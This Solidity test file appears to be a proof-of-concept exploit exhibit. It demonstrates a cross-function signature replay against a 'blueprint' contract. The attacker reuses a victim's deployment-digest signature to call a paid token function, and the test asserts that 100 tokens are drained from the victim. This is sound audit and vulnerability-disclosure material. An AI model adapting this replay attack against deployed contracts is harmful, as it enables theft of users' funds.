// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_394_L07_r1 is ExhibitHarness {
    address internal victim;
    uint256 internal constant VICTIM_PK = 0xA11CE;
    address internal constant ATTACKER = address(0xBEEF);
    bytes32 internal constant PID = keccak256("cross-function-project");
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant URL = "app.crestal.network";

    function _setup() private {
        victim = vm.addr(VICTIM_PK);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Victim signs the shared deployment digest (same for NFT/whitelist/token variants).
        bytes32 digest = blueprint.getRequestDeploymentDigest(PID, PROPOSAL, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the signature into the paid token path.
        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(PID, PROPOSAL, address(0), URL, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "victim drained via cross-function signature replay");
    }
}
